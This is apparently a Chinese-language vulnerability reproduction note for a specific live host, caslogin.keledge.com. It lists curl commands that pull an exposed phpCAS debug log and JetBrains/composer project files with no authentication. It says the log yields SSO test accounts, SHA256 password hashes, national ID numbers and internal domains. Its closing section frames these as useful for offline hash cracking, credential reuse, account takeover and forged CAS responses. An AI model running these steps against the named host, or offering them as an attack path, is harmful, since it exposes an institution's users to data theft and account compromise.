# caslogin.keledge.com phpCAS 调试日志与源码/工程文件零鉴权暴露

## 前置条件
- 目标部署 apereo/phpCAS 1.3.8 客户端，且把库源码目录 source/ 与 JetBrains 工程目录 .idea/ 直接放在 web 根，未做访问控制。
- phpCAS 开启 debugLog，日志 /gliet/phpCAS.log 落地在 web 根并被直接 serve。
- 无需任何登录态/凭据。

## 复现命令
```bash
# 1) 下载调试日志（泄露机构测试账号、服务密码哈希、身份证、内部域名、phpCAS 配置）
curl -sk https://caslogin.keledge.com/gliet/phpCAS.log | wc -c
# 预期约 135405 字节

curl -sk https://caslogin.keledge.com/gliet/phpCAS.log | grep -E 'authenticated as|FWMM|SFZH|setNoCasServerValidation|Final URI'

# 2) 确认组件与版本（.idea/.name 泄露工程名）
curl -sk https://caslogin.keledge.com/.idea/.name
# 预期: phpCAS-1.3.8

# 3) 泄露 web 目录结构与源码文件路径
curl -sk https://caslogin.keledge.com/.idea/workspace.xml
# 预期: <project>... file://$PROJECT_DIR$/gliet/index.php、source/CAS.php、source/CAS/Client.php、source/CAS/Languages/English.php ...

# 4) 确认源码目录映射到 web 根
curl -sk https://caslogin.keledge.com/composer.json
# 预期: {"name":"apereo/phpcas",...,"autoload":{"classmap":["source/"]}}
```

## 判据
- /gliet/phpCAS.log 返回 200，body 为 application/octet-stream 的大段调试日志，含 "Session is authenticated as:"、Attribute [FWMM]=<REDACTED>、Attribute [SFZH]=<REDACTED>、phpCAS::setNoCasServerValidation()、Final URI 指向内部域名。
- .idea/.name、.idea/workspace.xml、composer.json 均可直接 200 读取，无需鉴权。

## 失败时的常见原因
- 日志已移出 web 根或 nginx 拒绝 .log/.idea → 返回 403/404。
- phpCAS 未开启 debugLog → 日志不存在。
- 库源码放在 vendor/ 而非 web 根 → composer.json classmap 路径不同、source/ 不直接映射到 web 根。

## 价值
- 拿到机构 SSO 测试账号名与密码 SHA256 哈希（可离线爆破）、身份证号、内部域名，支撑身份面侦察与后续凭据复用/账号接管。
- 确认客户端 setNoCasServerValidation（关闭 CAS 服务端证书校验），为伪造 CAS 响应/中间人攻击提供前提。